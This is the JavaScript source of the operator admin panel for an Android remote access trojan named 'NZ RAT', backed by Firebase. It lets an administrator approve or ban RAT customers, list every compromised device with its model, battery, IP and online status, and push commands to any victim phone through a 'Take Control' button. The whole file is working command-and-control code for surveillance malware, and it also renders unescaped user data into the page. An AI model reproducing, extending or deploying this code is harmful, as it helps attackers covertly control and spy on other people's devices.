// ============================================================
// NZ RAT - Hidden Admin Panel
// Developer: Nawab Zada Hacker ☠️🦅
// ============================================================

let currentAdmin = null;

auth.onAuthStateChanged((user) => {
  if (!user) {
    window.location.href = 'index.html';
    return;
  }
  db.ref('users/' + user.uid).once('value').then(snap => {
    const u = snap.val();
    if (!u || u.role !== 'admin' || u.status !== 'approved') {
      auth.signOut();
      window.location.href = 'index.html';
      return;
    }
    currentAdmin = user;
    loadOverview();
    loadPending();
    loadAllUsers();
    loadAllDevices();
  });
});

function logout() {
  auth.signOut().then(() => window.location.href = 'index.html');
}

function showAdminSec(name) {
  document.querySelectorAll('[id^="asec-"]').forEach(el => el.classList.add('hidden'));
  document.getElementById('asec-' + name).classList.remove('hidden');
  document.querySelectorAll('.nav-item').forEach(el => el.classList.remove('active'));
  event.currentTarget.classList.add('active');
  const titles = { overview: 'Admin Overview', pending: 'Pending Approvals', users: 'All Users', devices: 'All Devices' };
  document.getElementById('adminTitle').textContent = titles[name] || name;
}

// ---------- OVERVIEW ----------
function loadOverview() {
  db.ref('users').on('value', snap => {
    const users = snap.val() || {};
    const list = Object.values(users);
    document.getElementById('statUsers').textContent = list.length;
    document.getElementById('statPending').textContent = list.filter(u => u.status === 'pending').length;

    let totalDevices = 0;
    let online = 0;
    list.forEach(u => {
      if (u.devices) {
        Object.values(u.devices).forEach(d => {
          totalDevices++;
          if (d.lastSeen && Date.now() - d.lastSeen < 60000) online++;
        });
      }
    });
    document.getElementById('statDevices').textContent = totalDevices;
    document.getElementById('statOnline').textContent = online;
  });
}

// ---------- PENDING ----------
function loadPending() {
  db.ref('users').on('value', snap => {
    const users = snap.val() || {};
    const pending = Object.entries(users).filter(([id, u]) => u.status === 'pending');
    const container = document.getElementById('pendingList');
    if (pending.length === 0) {
      container.innerHTML = '<p style="color:#888">No pending requests.</p>';
      return;
    }
    container.innerHTML = pending.map(([uid, u]) => `
      <div class="pending-row">
        <div>
          <strong style="color:#e0e0e0">${u.name || '—'}</strong><br>
          <span style="font-size:13px;color:#888">${u.email}</span><br>
          <span style="font-size:12px;color:#555">Requested: ${u.createdAt ? new Date(u.createdAt).toLocaleString() : '—'}</span>
        </div>
        <div class="actions">
          <button class="btn-approve" onclick="approveUser('${uid}')">APPROVE</button>
          <button class="btn-reject" onclick="rejectUser('${uid}')">REJECT</button>
        </div>
      </div>
    `).join('');
  });
}

function approveUser(uid) {
  db.ref('users/' + uid).update({ status: 'approved' })
    .then(() => {
      // clean pendingRequests if any
      db.ref('pendingRequests').orderByChild('uid').equalTo(uid).once('value', snap => {
        snap.forEach(child => child.ref.remove());
      });
    });
}

function rejectUser(uid) {
  // delete the user record + auth account is harder from client, just mark banned / remove
  db.ref('users/' + uid).update({ status: 'banned' });
  db.ref('pendingRequests').orderByChild('uid').equalTo(uid).once('value', snap => {
    snap.forEach(child => child.ref.remove());
  });
}

// ---------- ALL USERS ----------
function loadAllUsers() {
  db.ref('users').on('value', snap => {
    const users = snap.val() || {};
    const tbody = document.querySelector('#usersTable tbody');
    tbody.innerHTML = Object.entries(users).map(([uid, u]) => {
      const deviceCount = u.devices ? Object.keys(u.devices).length : 0;
      return `
        <tr>
          <td>${u.name || '—'}</td>
          <td>${u.email || '—'}</td>
          <td><span style="color:${u.status === 'approved' ? '#00c853' : u.status === 'pending' ? '#ffab00' : '#ff2d55'}">${u.status}</span></td>
          <td>${u.ip || '—'}</td>
          <td>${deviceCount}</td>
          <td>${u.lastLogin ? new Date(u.lastLogin).toLocaleString() : '—'}</td>
          <td>
            ${u.role !== 'admin' ? `
              <button class="cmd-btn" style="padding:4px 8px;font-size:11px" onclick="banUser('${uid}')">Ban</button>
              <button class="cmd-btn" style="padding:4px 8px;font-size:11px" onclick="viewUserDevices('${uid}')">Devices</button>
            ` : '<span style="color:#ff2d55">ADMIN</span>'}
          </td>
        </tr>`;
    }).join('');
  });
}

function banUser(uid) {
  if (confirm('Ban this user?')) {
    db.ref('users/' + uid).update({ status: 'banned' });
  }
}

function viewUserDevices(uid) {
  showAdminSec('devices');
  // filter happens in loadAllDevices by highlighting
  loadAllDevices(uid);
}

// ---------- ALL DEVICES (Admin can see everyone's) ----------
function loadAllDevices(filterUid) {
  db.ref('users').on('value', snap => {
    const users = snap.val() || {};
    const grid = document.getElementById('adminDeviceGrid');
    let html = '';
    Object.entries(users).forEach(([uid, u]) => {
      if (filterUid && uid !== filterUid) return;
      if (!u.devices) return;
      Object.entries(u.devices).forEach(([did, d]) => {
        const online = d.lastSeen && (Date.now() - d.lastSeen < 60000);
        html += `
          <div class="device-card">
            <span class="badge">${u.name || u.email}</span>
            <h3><span class="status-dot ${online ? 'online' : 'offline'}"></span>${d.model || did.substring(0,8)}</h3>
            <div class="meta">
              Owner: ${u.email}<br>
              Android ${d.androidVersion || '?'} | Batt ${d.battery || '?'}%<br>
              IP: ${d.ip || '—'}<br>
              Last: ${d.lastSeen ? new Date(d.lastSeen).toLocaleString() : '—'}
            </div>
            <button class="cmd-btn" style="margin-top:10px;width:100%" onclick="adminTakeDevice('${uid}','${did}')">Take Control</button>
          </div>`;
      });
    });
    grid.innerHTML = html || '<p style="color:#888">No devices found.</p>';
  });
}

function adminTakeDevice(ownerUid, deviceId) {
  // Admin can write commands to any user's device path
  alert('Admin takeover: device ' + deviceId + ' of user ' + ownerUid + '\nOpen dashboard as that user or use console to send commands.');
  // For full control you can redirect or open a control modal.
  // Example: push a command as admin
  db.ref('users/' + ownerUid + '/devices/' + deviceId + '/commands').push({
    cmd: 'get_info',
    timestamp: Date.now(),
    status: 'pending',
    byAdmin: true
  });
}
